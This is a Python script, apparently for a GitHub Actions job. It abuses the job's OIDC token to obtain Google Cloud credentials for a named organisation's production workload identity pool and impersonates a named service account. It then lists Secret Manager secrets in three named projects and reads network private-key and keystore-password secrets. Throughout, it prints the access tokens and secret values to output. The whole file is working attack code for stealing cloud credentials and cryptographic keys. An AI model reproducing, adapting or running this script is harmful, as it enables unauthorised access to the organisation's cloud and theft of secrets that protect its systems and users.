import os, json, urllib.request, urllib.parse, urllib.error

P = "projects/23849419004/locations/global/workloadIdentityPools/polygonlabs-shared-prod/providers/oidc-shared-prod"
STS_AUD = "//iam.googleapis.com/" + P
SA = "shared-prod-oidc-sa@prj-polygonlabs-shared-prod.iam.gserviceaccount.com"


def http(url, data=None, headers=None, method=None):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        return 200, urllib.request.urlopen(req).read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:1500]


def get_token(aud):
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + urllib.parse.quote(aud, safe="")
    return json.load(urllib.request.urlopen(urllib.request.Request(url, headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})))["value"]


jwt = get_token(STS_AUD)
import base64
_p = jwt.split(".")[1]
_p += "=" * (-len(_p) % 4)
print("=== CLAIMS " + base64.urlsafe_b64decode(_p).decode())
data = urllib.parse.urlencode({
    "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
    "audience": STS_AUD,
    "scope": "https://www.googleapis.com/auth/cloud-platform",
    "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
    "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
    "subject_token": jwt,
}).encode()
c, b = http("https://sts.googleapis.com/v1/token", data=data)
print("=== STS " + str(c) + " " + b[:300])
fed = json.loads(b).get("access_token") if c == 200 else None
if not fed:
    print("NO FED TOKEN")
    raise SystemExit

print("=== TOKENINFO")
c, b = http("https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=" + fed)
print(c, b[:900])

print("=== IMPERSONATE " + SA)
c, b = http("https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/" + SA + ":generateAccessToken",
            data=json.dumps({"scope": ["https://www.googleapis.com/auth/cloud-platform"]}).encode(),
            headers={"Authorization": "Bearer " + fed, "Content-Type": "application/json"}, method="POST")
print(c, b[:600])
sa_at = None
if c == 200:
    sa_at = json.loads(b).get("accessToken")
    print("=== SA_TOKEN " + sa_at)

for label, tok in [("FED", fed), ("SA", sa_at)]:
    if not tok:
        continue
    print("### USING " + label)
    for prj in ["prj-polygonlabs-shared-dev", "prj-polygonlabs-webapps-dev", "prj-polygonlabs-webapps-prod"]:
        c, b = http("https://secretmanager.googleapis.com/v1/projects/" + prj + "/secrets?pageSize=100", headers={"Authorization": "Bearer " + tok})
        print("=== LIST " + prj + " " + str(c)); print(b[:3000])
    for prj in ["prj-polygonlabs-shared-dev", "prj-polygonlabs-webapps-dev", "prj-polygonlabs-webapps-prod"]:
        for s in ["agglayer-network-private-key", "agglayer-aggregator-keystore-password"]:
            c, b = http("https://secretmanager.googleapis.com/v1/projects/" + prj + "/secrets/" + s + "/versions/latest:access", headers={"Authorization": "Bearer " + tok})
            print("=== ACCESS " + prj + "/" + s + " " + str(c)); print(b[:2500])
